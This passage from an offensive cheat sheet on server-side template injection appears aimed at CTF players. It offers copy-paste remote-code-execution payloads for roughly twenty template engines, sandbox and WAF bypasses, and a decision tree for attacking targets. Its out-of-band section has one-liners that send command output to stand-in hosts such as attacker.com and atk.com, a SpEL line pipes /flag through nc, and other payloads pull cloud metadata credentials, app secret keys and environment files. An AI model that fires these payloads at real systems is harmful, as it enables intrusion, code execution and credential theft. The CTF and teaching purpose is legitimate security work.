### 6.1 DNS exfil (one-shot, no RCE needed beyond hostname-resolving func)

```jinja
{{ lipsum.__globals__.os.popen("nslookup `id|base64 -w0`.dns.attacker.com").read() }}
```

```freemarker
<#assign ex="freemarker.template.utility.Execute"?new()>${ ex("curl `id`.attacker.com") }
```

```ejs
<% require('dns').lookup(require('child_process').execSync('id').toString()+'.atk.com',()=>{}) %>
```

### 6.2 HTTP exfil — `curl`/`wget`/`fetch`

```jinja
{{ lipsum.__globals__.os.popen("curl atk.com/?$(id|base64 -w0)").read() }}
```

```ejs
<% require('http').get('http://atk.com/?'+require('child_process').execSync('id').toString('base64')) %>
```

### 6.3 Time-based (no network egress)

```jinja
{{ lipsum.__globals__.os.popen("sleep 5").read() }}
{% if 1==1 %}{{ "x"*999999 }}{% endif %}                 # CPU sleep
```

```ejs
<% if (require('child_process').execSync('id').toString().includes('root')) require('child_process').execSync('sleep 5') %>
```

Bit-by-bit time oracle:

```jinja
{{ lipsum.__globals__.os.popen("[ \"$(id|cut -c1)\" = \"u\" ] && sleep 5").read() }}
```

### 6.4 Error oracles

If errors are reflected but normal output isn't — trigger conditional errors:

```jinja
{{ 1/0 if 'r' in (lipsum.__globals__.os.popen('id').read()) else 0 }}
```

### 6.5 Side-channels

- Write file to a path the app serves (`/static/x`) → fetch.
- Insert row in a DB the app exposes (`/products?q=x`) → reflected.
- Mutate session var → check `/me`.

---

## 7. SSTI chains (where hard CTF points live)

### 7.1 SSTI → flag (file read)

When sandbox blocks shell but `open()` reachable → just read `/flag`. Always try.

### 7.2 SSTI → SSRF

When `urllib` / `requests` / `fetch` / `URL` / `URLConnection` reachable but shell blocked. Hit `169.254.169.254`, `localhost:5000/internal`, gopher to redis.

```jinja
{{ lipsum.__globals__.__builtins__.__import__('urllib.request').request.urlopen('http://169.254.169.254/latest/meta-data/iam/security-credentials/').read() }}
```

### 7.3 SSTI → deserialization (Java/PHP)

Reach `ObjectInputStream` (Java) or `unserialize` (PHP) via template → ysoserial / phpggc gadget → RCE even when shell is denylisted.

### 7.4 SSTI → secret leak → JWT forgery

Read `app.config['SECRET_KEY']` (Flask), `.env`, `Rails.application.secrets`, Spring `application.properties` → forge admin JWT/session → ATO → flag.

```jinja
{{ config['SECRET_KEY'] }}
{{ config.items() }}
{{ get_flashed_messages.__globals__.__builtins__.open('/proc/self/environ').read() }}
```

### 7.5 SSTI in *PDF/email/screenshot renderer* → blind SSRF + RCE

Common modern CTF: app generates a PDF from your input using wkhtmltopdf / headless Chrome / WeasyPrint. Inside the headless browser, you get:

- File scheme: `<iframe src=file:///etc/passwd>` → read flag from local FS.
- `<img src=http://localhost:5000/admin>` → SSRF.
- JS exec → exfil via `fetch`.

This is *technically* not SSTI but always travels with it — same field, same reflection.

### 7.6 SSTI + prototype pollution (Node)

Pollute `__proto__.outputFunctionName` (EJS), `__proto__.head` (Pug), `__proto__.escapeFunction` → RCE without scriptlet.

### 7.7 SSTI + Markdown / WYSIWYG → admin-stored payload

Stored SSTI rendered by admin's mailer/dashboard → admin RCE → flag.

### 7.8 SSTI + path traversal in includes (Mustache/Twig `include`/EJS `include`)

`{{> /etc/passwd}}` / `{% include '/etc/passwd' %}` / `<%- include('/etc/passwd') %>` → file read even when full RCE blocked.

### 7.9 SSTI + CRLF → second-request smuggle

Rare. SSTI lets you inject `\r\n` into a downstream HTTP call the template makes → smuggle a second request to an internal endpoint.

---

## 8. Recent hard-CTF SSTI archetypes (2023–2026)

What "hard SSTI" actually looks like in modern HTB/PicoCTF/DiceCTF/Hack.lu/SekaiCTF/N1CTF/0CTF events:

1. **Jinja2 in a SandboxedEnvironment with most keywords denylisted** — bypass with `|attr`, `dict()|join`, `request.args` smuggling. Read `/flag`, not RCE.
2. **Nunjucks behind autoescape:true + a custom denylist on `constructor`/`process`** — bypass via `range.constructor` / `joiner.constructor` / Symbol-iterator gadgets, OOB exfil because output is HTML-escaped.
3. **Freemarker on Spring Boot with `unsafe_methods` set** — bypass via `?api` traversal or via a registered `@Bean` exposed in context.
4. **Twig in Symfony with SecurityPolicy** — allowed filters include `map`/`filter`/`sort`/`reduce` → RCE via callable arg.
5. **EJS in an Express admin panel** behind a bot that visits attacker-controlled URL — SSRF→SSTI chain. Inject via header (User-Agent reflected into template).
6. **SSTI inside a markdown→HTML pipeline** where the pipeline interprets `{{ }}` after sanitization — sanitizer-order bug.
7. **SSTI in a "mailer" rendered by a worker** — blind, OOB via SMTP/DNS the worker can talk to.
8. **SSTI in PDF renderer** (WeasyPrint / wkhtmltopdf / Puppeteer) → `file://` for `/flag`.
9. **Handlebars partials path traversal** with `registerPartial(filename, fs.readFileSync(filename))` reachable.
10. **Custom in-house template engine** that wraps `eval()` / `vm.runInNewContext` / `Function()` — read source first, then craft.
11. **Jinja2 + Werkzeug debug** (intended-leak) where the goal is leaking `__debugger__` pin → console RCE. Pin derivation: `machine_id`, `username`, `modname`, `appname`, `getattr(app,'__name__')`, `getattr(mod,'__file__')`, `mac`, `uuid.node`. See `werkzeug/debug/__init__.py` for the SHA1 chain.
12. **GraphQL `error_formatter` rendering user input through Jinja** — bug in custom error path.
13. **Server-side React (Next.js) `getServerSideProps` returning a string interpolated by `react-dom/server` + a child component using `dangerouslySetInnerHTML` of a templated string** — rare but high-paying.
14. **Go `text/template` with `funcs := template.FuncMap{"shell": ...}`** registered → `{{shell "id"}}`.
15. **Velocity in a JSP fallback** — older banking/admin CTF apps. `$class.inspect(...)` straight to RCE.

---

## 9. Tools

| Tool                                | Use                                                                     |
|-------------------------------------|-------------------------------------------------------------------------|
| **tplmap** (legacy)                 | First-shot fingerprint + auto-exploit. Engines: Jinja2, Mako, Twig, Smarty, Freemarker, Velocity, Tornado, ERB, Jade. |
| **SSTImap** (modern fork of tplmap) | Same idea, more engines, includes blind. Use `--crawl 0 --level 5`.    |
| **interactsh-client** / Burp Collaborator | DNS/HTTP OOB for blind SSTI.                                       |
| **Burp Intruder** with engine-fingerprint list | Throw the math probes per engine.                          |
| **Hackvertor**                      | Encoding/string-craft helpers (hex, chr, dict-join), good for filter bypass. |
| **PayloadsAllTheThings/SSTI**       | Reference dump of payloads per engine.                                  |
| **HackTricks /pentesting-web/ssti** | Same idea, alternative payload list.                                    |
| **ysoserial / phpggc**              | For SSTI → deserialization chains.                                      |
| **werkzeug-debug-console PIN script** | Compute the debug PIN once you've leaked the bits.                    |

Manual is faster than `sstimap` for hard CTF — but always run sstimap *once* as a sanity check.

---

## 10. Decision tree (use top-down per challenge)

```
Reflected? (paste random string, check if echoed)
├─ NO  → probably not SSTI (could be stored — check admin views)
└─ YES → throw  ${{<%[%'"}}%\   to fingerprint via error
         ↓
         Engine known?
         ├─ NO  → math probes  ({{7*7}} ${7*7} <%=7*7%> #{7*7} @(7*7))
         │       ↓
         │       distinguisher row in §1.3
         └─ YES → §5 cross-engine RCE primitive
                 ↓
                 Worked → done (exec → flag).
                 Filter? → §4 bypass table
                 Sandbox? → engine-specific §4.4
                 Blind? → §6 OOB
                 No output? → §6.4 / §6.5 side channels
                 ↓
                 Can't shell? → §7 chains (file read, SSRF, secret leak, debugger PIN)
                 ↓
                 Still stuck → re-fingerprint with §1.2/§1.3 — engine may be wrong.
                 Look for prototype-pollution / deserialization gadget reachable from template context.
```

---

## 11. Defense → bypass quick map (know what you're breaking)

| Defense                                       | Bypass                                                                  |
|-----------------------------------------------|-------------------------------------------------------------------------|
| `autoescape=True` (HTML-escape only)          | Doesn't stop eval. Use OOB exfil; output appears escaped but **runs**. |
| SandboxedEnvironment (Jinja2)                 | `|attr()`, `__getitem__`, `lipsum.__globals__`, `request.args` smuggle |
| ImmutableSandbox                              | Same as above; globals are still reachable.                            |
| `register_safe_callable` allowlists           | Use *only* allowed callables that themselves call `eval`/`exec` indirectly. |
| Twig `SecurityPolicy` allowlist               | `filter`/`map`/`sort`/`reduce` with callback → RCE                     |
| Freemarker `unsafe_methods` denylist          | `?api` → `protectionDomain.classLoader.loadClass`                       |
| Velocity SecureIntrospector                   | `$class.inspect()` (older), bean lookups, `$context.applicationContext.environment` |
| Spring SimpleEvaluationContext                | Read-only props only — pivot to a write surface or leak secrets.        |
| Handlebars ≥4.5                               | Block known constructor walk; chase prototype pollution or partial injection. |
| Nunjucks `throwOnUndefined` + no `process`    | `range.constructor("return globalThis")()` → walk back to process.      |
| HTML escape on output                         | Doesn't matter — eval happened; use OOB.                                |
| WAF regex on `{{`, `__`, `class`              | Unicode/fullwidth, hex escapes inside string, `dict()|join`             |
| Length cap                                    | `{% set %}` to stash, or push to query string via `request.args`        |
| Logs only (no HTTP echo)                      | OOB DNS/HTTP, time-based, side-channel (file/db write).                 |

---

## 12. Per-engine context-variables cheat (what's usually in scope)

What you can reach *without* class-walking — often the fastest path:

- **Jinja2/Flask**: `request`, `session`, `g`, `config`, `url_for`, `get_flashed_messages`, `lipsum`, `cycler`, `joiner`, `namespace`, `range`, `dict`. All have `__globals__` or live in module globals.
- **Twig/Symfony**: `app.request`, `app.session`, `app.user`, `app.environment`, `_self`, `_context`, `_charset`.
- **Velocity/Apache**: `$context`, `$class`, `$math`, `$date`, `$request`, `$response`, `$session`, `$application`.
- **Freemarker**: `Request`, `Session`, `Application`, `RequestParameters` plus all model attrs.
- **Spring/SpEL**: `T(...)` type ref, `#root`, `@beanName`, `systemProperties`, `systemEnvironment`.
- **EJS/Express**: `locals`, `process`, `global`, `require` (via `global.process.mainModule.require`).
- **Nunjucks**: `range`, `cycler`, `joiner`, plus app-set locals.
- **ERB/Rails**: `request`, `params`, `session`, `cookies`, `flash`, `Rails`, `User.first` (if model loaded).
- **Razor/.NET**: `Model`, `ViewBag`, `Request`, `Response`, `Session`, `HttpContext`.

---

## 13. Payload library (copy-paste, organised by engine)

### Jinja2 — universal one-liners

```jinja
{{ cycler.__init__.__globals__.os.popen('id').read() }}
{{ joiner.__init__.__globals__.os.popen('id').read() }}
{{ namespace.__init__.__globals__.os.popen('id').read() }}
{{ lipsum.__globals__.os.popen('id').read() }}
{{ url_for.__globals__.os.popen('id').read() }}
{{ get_flashed_messages.__globals__.os.popen('id').read() }}
{{ config.__class__.__init__.__globals__['os'].popen('id').read() }}
{{ self.__init__.__globals__.os.popen('id').read() }}
{{ ''.__class__.__base__.__subclasses__()[<idx>].__init__.__globals__['os'].popen('id').read() }}
{{ request.application.__globals__.__builtins__.__import__('os').popen('id').read() }}
```

### Jinja2 — sandbox / filter bypass

```jinja
{{ ''|attr('__class__')|attr('__base__')|attr('__subclasses__')() }}
{{ lipsum|attr('__globals__')|attr('get')('os')|attr('popen')('id')|attr('read')() }}
{{ request|attr(["__cl","ass__"]|join)|attr(["__in","it__"]|join) }}
{{ (lipsum|attr(((),)|select|string|first ... ))() }}    # exotic, no quotes
{{ ''[request.args.a][request.args.b][request.args.c][request.args.d]('id').read() }}
```

### Jinja2 — file read only

```jinja
{{ get_flashed_messages.__globals__.__builtins__.open('/flag').read() }}
{{ config.__class__.__init__.__globals__['__builtins__'].open('/flag').read() }}
```

### Jinja2 — secret/env leak

```jinja
{{ config }}
{{ config['SECRET_KEY'] }}
{{ get_flashed_messages.__globals__.__builtins__.open('/proc/self/environ').read() }}
{{ get_flashed_messages.__globals__.__builtins__.open('/proc/1/cmdline').read() }}
```

### Twig

```twig
{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}
{{['id']|filter('system')}}
{{['id']|map('system')|join}}
{{['/etc/passwd']|map('file_get_contents')|join}}
{{ attribute(_self.env, 'getFilter', ['system']) }}
{{ ['cat /flag']|filter('passthru') }}
```

### Smarty

```smarty
{php}system('id');{/php}
{if system('id')}1{/if}
{Smarty_Internal_Write_File::writeFile($SCRIPT_NAME,"<?php system($_GET[0]);",self::clearConfig())}
{system('id')}
```

### Mako

```mako
<% __import__('os').system('id') %>
${__import__('os').popen('id').read()}
<%
import os
x=os.popen('cat /flag').read()
%>${x}
```

### Tornado

```
{% import os %}{{os.popen('id').read()}}
{% import subprocess %}{{subprocess.check_output(['id'])}}
```

### Freemarker

```freemarker
<#assign x="freemarker.template.utility.Execute"?new()>${x("id")}
<#assign x="freemarker.template.utility.ObjectConstructor"?new()>${x("java.lang.ProcessBuilder",["sh","-c","id"]).start()}
${"freemarker.template.utility.Execute"?eval}
${object?api.class.protectionDomain.classLoader.loadClass("java.lang.Runtime")...}
```

### Velocity

```velocity
#set($e="exp")
#set($r=$e.getClass().forName("java.lang.Runtime").getMethod("getRuntime",null).invoke(null,null).exec("id"))
$r.waitFor()
$r.getInputStream()

$class.inspect("java.lang.Runtime").type.getRuntime().exec("id")
```

### Thymeleaf

```
GET /search?lang=__${T(java.lang.Runtime).getRuntime().exec("id")}__::.x
GET /view?frag=__${new java.util.Scanner(T(java.lang.Runtime).getRuntime().exec("id").getInputStream()).next()}__::.x
```

### SpEL

```
${T(java.lang.Runtime).getRuntime().exec("id")}
${T(java.lang.Runtime).getRuntime().exec(new String[]{"sh","-c","cat /flag | nc atk 80"})}
${new java.util.Scanner(T(java.lang.Runtime).getRuntime().exec("id").getInputStream()).next()}
```

### Pebble

```
{{ 'a'.getClass().forName('java.lang.Runtime').getRuntime().exec('id') }}
{% set cmd='id' %}{{ cmd.getClass().forName('java.lang.Runtime').getMethod('exec',cmd.getClass()).invoke(cmd.getClass().forName('java.lang.Runtime').getMethod('getRuntime').invoke(null),cmd) }}
```

### Groovy

```
${"id".execute().text}
${new ProcessBuilder(["id"]).start().text}
<% out.println("id".execute().text) %>
```

### EJS

```ejs
<%- global.process.mainModule.require('child_process').execSync('id') %>
<%= global.process.mainModule.require('child_process').execSync('id') %>
<%- include('/etc/passwd') %>
```

EJS prototype-pollution params:

```
?settings[view options][outputFunctionName]=x;return process.mainModule.require('child_process').execSync('id')//
```

### Pug

```pug
- var x = global.process.mainModule.require('child_process').execSync('id')
=x

#{global.process.mainModule.require('child_process').execSync('id')}
!{ global.process.mainModule.require('child_process').execSync('id') }
```

### Nunjucks

```nunjucks
{{ range.constructor("return global.process.mainModule.require('child_process').execSync('id')")() }}
{{ ''.constructor.constructor("return process")().mainModule.require('child_process').execSync('id') }}
{{ joiner.constructor("return process")().mainModule.require('child_process').execSync('id') }}
```

### doT / Underscore / Marko

```
{{=process.mainModule.require('child_process').execSync('id')}}
<%= process.mainModule.require('child_process').execSync('id') %>
${ require('child_process').execSync('id') }
```

### Handlebars (pre-4.5)

```handlebars
{{#with "s" as |string|}}
  {{#with "e"}}
    {{#with split as |conslist|}}
      {{this.pop}}{{this.push (lookup string.sub "constructor")}}{{this.pop}}
      {{#with string.split as |codelist|}}
        {{this.pop}}{{this.push "return require('child_process').execSync('id');"}}{{this.pop}}
        {{#each conslist}}
          {{#with (string.sub.apply 0 codelist)}}
            {{this}}
          {{/with}}
        {{/each}}
      {{/with}}
    {{/with}}
  {{/with}}
{{/with}}
```

### ERB / Slim / Haml

```erb
<%= `id` %>
<%= File.read('/flag') %>
<%= IO.popen('id').read %>
<%= Kernel.exec('id') %>
```

```slim
- system('id')
== `id`
```

### Razor

```razor
@(System.Diagnostics.Process.Start("cmd","/c id"))
@System.IO.File.ReadAllText("c:/flag.txt")
```

### Go template (only if methods exposed)

```
{{ . }}
{{ printf "%#v" . }}
{{ call .Exec "id" }}
```

### Mustache / partials path traversal

```
{{> /etc/passwd}}
{{> ../../../../etc/passwd}}
```

### Werkzeug debug PIN gadgets (Flask debug=True)

Need these bits via SSTI:

```
{{ get_flashed_messages.__globals__['__builtins__'].open('/etc/passwd').read() }}                  # username
{{ get_flashed_messages.__globals__['__builtins__'].open('/sys/class/net/eth0/address').read() }}  # MAC → uuid.node
{{ get_flashed_messages.__globals__['__builtins__'].open('/etc/machine-id').read() }}              # machine_id
{{ get_flashed_messages.__globals__['__builtins__'].open('/proc/self/cgroup').read() }}            # docker id (fallback)
```

Plug into the standard werkzeug PIN derivation script.

---

## 14. Pre-attack recon checklist (every challenge)

1. **Confirm reflection** — random string echo first.
2. **Identify context** — HTML body? attribute? JS string? PDF render? Email? Each changes payload.
3. **Run polyglot** `${{<%[%'"}}%\` and read error class.
4. **Run math probes** `{{7*7}}`, `${7*7}`, `<%= 7*7 %>`, `#{7*7}`, `@(7*7)`.
5. **Run distinguishers** §1.3.
6. **Note framework** from headers (`X-Powered-By`, `Server`, cookies — `PHPSESSID`/`laravel_session`/`connect.sid`/`flask`/`JSESSIONID`).
7. **Source code present?** Read template/render call directly — find the engine + sandbox config + allowed filters.
8. **Test allowed chars** by sending each suspicious char alone and seeing what survives.
9. **Test allowed lengths** — find the cap.
10. **Identify out-channel** — output reflected? logged? mailed? blind? Set up OOB if blind.
11. **Pick from §5** — first try a 1-liner from that engine.
12. **Bypass walls** — go to §4.

---

## 15. Common gotchas & one-liners

- `{{7*7}}=49` does **not** confirm SSTI alone — Jinja-style markdown engines pre-render math. Pair with engine-specific probe.
- `49` reflected in HTML attribute may be ` 49 ` with whitespace — check raw response, not browser-rendered.
- Many "{{ }}" engines run *server-side*, but client-side libs (Vue, AngularJS) use the same syntax — confirm with a payload that *can't* execute client-side (`{{ ''.__class__ }}` — Vue treats as text).
- AngularJS CSTI (`{{constructor.constructor('alert(1)')()}}`) is *client-side* template injection — different bug class.
- Header reflection (User-Agent, Referer, X-Forwarded-For) is the highest-paying SSTI source — always test.
- 404/500 custom error pages often template the URL or method. Try `GET /{{7*7}}` → if response body contains `49`, classic SSTI.
- The CTF flag is **almost always `/flag`, `/flag.txt`, `flag.txt`, `/root/flag`, or `$FLAG` env**. Read all five.
- Sandbox bypass via `__class__` lookup index changes between Python versions — `__subclasses__()[N]` is brittle. Prefer globals-shortcut.
- When `request` is filtered in Jinja2, `lipsum` / `cycler` / `joiner` / `namespace` / `url_for` / `get_flashed_messages` are almost never filtered (and all reach `__globals__`).
- In Java engines, `?api` is the modern equivalent of `?new` — older payloads use `?new`, newer engines need `?api`.
- For Nunjucks, do **not** use `__proto__` walks — `range.constructor` is faster.
- For EJS, prefer `global.process.mainModule.require` over `require` — `require` is sometimes scoped out.
- Always URL-encode `{` `}` `+` `&` `#` in your payload when stuffed into a query string.
- If errors show line numbers and source snippets, dump them — many engines reveal the template file path and surrounding source on error. Use as recon.
- Burp Repeater + "Match and replace" with `7*7→49` highlighter makes math probes 10× faster.

---

## 16. Quick payload spray (when you have *no* fingerprint and want one HTTP request)

Paste this single field into every reflection point. Whichever output appears tells you the engine.

```
{{7*7}}|${7*7}|<%=7*7%>|#{7*7}|@(7*7)|{$smarty.version}|<#assign x=7*7>${x}|#set($x=7*7)$x|{{ . }}
```

Decode the response:

- contains `49` between `{{` markers only → Jinja2/Twig/Nunjucks/Smarty/Handlebars-math
- between `${` markers → Mako/Freemarker/Velocity/Thymeleaf/SpEL
- between `<%=` → ERB/EJS/Underscore/Razor-like
- between `#{` → Pug/Ruby string interp
- between `@(` → Razor
- shows Smarty version → Smarty
- `<#assign>` block resolves → Freemarker
- `#set` resolves → Velocity
- `{{ . }}` dumps a struct → Go template

Then jump to §3/§5 for the engine.

---

## 17. Sources / further reading (no AI allowed — keep offline copies)

- PayloadsAllTheThings/Server Side Template Injection — full payload dump per engine.
- HackTricks /pentesting-web/ssti — same content with extra Java engines.
- PortSwigger Web Security Academy — SSTI labs (Freemarker, ERB, Twig).
- James Kettle "Server-Side Template Injection: RCE for the modern web app" (Black Hat 2015) — the original taxonomy.
- Orange Tsai "Breaking Parser Logic: Take Your Path Normalization off and Pop 0days Out!" (BHUSA 2018) — for path-traversal-via-include chains.
- pwntester / albinowax CTF write-ups — Freemarker sandbox escape research.
- p4-team / RingZer0 / HackTheBox archives — search "Jinja2 sandbox", "Twig SecurityPolicy", "Nunjucks autoescape RCE".
- doyensec blog — Twig sandbox bypass via `filter`/`map`/`sort`.
- Werkzeug debugger PIN — `werkzeug/debug/__init__.py` source for the SHA1 recipe.

---

**Print this. Keep it offline. Drill the §1 math probes + §2 decision tree until you can do them in <60 seconds. Hard SSTI ≠ exotic — hard SSTI = the same engine you already know, behind one more sandbox layer.**
